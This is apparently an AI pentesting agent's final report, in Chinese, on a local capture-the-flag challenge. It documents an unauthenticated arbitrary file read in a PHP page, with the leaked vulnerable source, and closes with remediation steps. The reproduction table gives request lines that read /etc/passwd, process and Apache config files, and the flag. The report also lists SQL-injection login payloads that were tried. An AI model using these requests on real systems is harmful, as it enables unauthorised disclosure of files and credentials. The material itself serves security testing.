# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结果\n\n**Flag：`flag{9adb79f5-0675-4f6b-b2ba-143ab5045c08}`**\n\n## 关键漏洞：`/private.php` 未授权任意文件读取（LFI，Critical）\n\n`/private.php` 无需登录即可访问，直接把 `$_GET['file']` 交给 `file_exists()/is_readable()/file_get_contents()`，无白名单、无过滤、无认证校验；同时 `?action=1` 还会列目录。\n\n泄露源码（`GET /private.php?file=private.php`）：\n\n```php\n$action = isset($_GET['action']) ? $_GET['action'] : null;\n$file   = isset($_GET['file'])   ? $_GET['file']   : null;\nif ($action) { $files = scandir('.'); ... echo \"\u003ctr\u003e\u003ctd\u003e$fileItem\u003c/td\u003e\u003c/tr\u003e\"; }\nif ($file) {\n    if (file_exists($file) \u0026\u0026 is_readable($file)) {\n        $content = file_get_contents($file);\n        echo \"\u003ch2\u003eContent of $file\u003c/h2\u003e\";\n        echo \"\u003cpre\u003e$content\u003c/pre\u003e\";\n    }\n}\n```\n\n## 复现链\n\n| 步骤 | 请求 | 观测 |\n|---|---|---|\n| 1 | `GET /private.php?action=1` | 列出脚本工作目录 `/var/www/html` 文件：`.htaccess`、`Dockerfile`、`Dockerfile.orig-backup-20260919`、`about.php`、`contact.php`、`home.php`、`images`、`index.php`、`login.php`、`private.php`、`style.css`、**`xbow-flag.txt`** |\n| 2 | `GET /private.php?file=/etc/passwd` | 返回完整 `/etc/passwd`（1722 字节），证明绝对路径任意读取 |\n| 3 | `GET /private.php?file=/etc/hostname`、`?file=/proc/1/cmdline` | `fab34d4f01f4`、`apache2\\x00-DFOREGROUND\\x00`，确认为 Docker 容器内 Apache |\n| 4 | `GET /private.php?file=/etc/apache2/apache2.conf` | 返回 Apache 主配置全文 |\n| 5 | `GET /private.php?file=xbow-flag.txt` | `\u003cpre\u003e\"flag{9adb79f5-0675-4f6b-b2ba-143ab5045c08}\"\u003c/pre\u003e` |\n\n`Dockerfile` 确认 flag 来源：`ARG FLAG` + `RUN sed -i s/@FLAG@/$FLAG/g xbow-flag.txt`。\n\n## 其余入口结论\n\n- 技术栈：Apache/2.4.54 (Debian)，PHP 7.4.33，无框架、无 JS 依赖。\n- `login.php`：`username`/`password` 多组 SQLi 载荷（`' OR 1=1 -- -`、`admin' -- -`、`\" OR 1=1 -- -`、`admin'#`、password 字段注入、默认 admin/admin）均返回统一 `Incorrect username/password`（响应恒为 1123 字节），未发现注入或认证绕过。\n- `contact.php`：插入型载荷无报错回显，仅返回固定感谢页。\n- `home.php`：未登录 302 到 `index.php`，伪造 Cookie 无效，未突破。\n- 目录枚举 88 条常见路径：仅 `/private/`(200)、`/images/`(403)、`/.htaccess`(403)、`/server-status`(403)，其余 404；无备份/源码泄露文件。\n\n## 修复建议\n\n1. 删除 `private.php` 的任意路径读取，改为固定文件名到固定路径的白名单映射，禁止用户直传路径。\n2. 用 `realpath()` 校验目标必须位于允许目录内，拒绝绝对路径与 `..`。\n3. 移除 `?action=1` 目录列举功能。\n4. flag、`Dockerfile`、备份文件不放在 Web 根目录，并加访问控制。\n\n风险已上报风险库（CRITICAL，path-traversal @ 127.0.0.1:33003/private.php），证据已沉淀至会话证据库。","identifier":"deliver_flag_and_findings"}
```

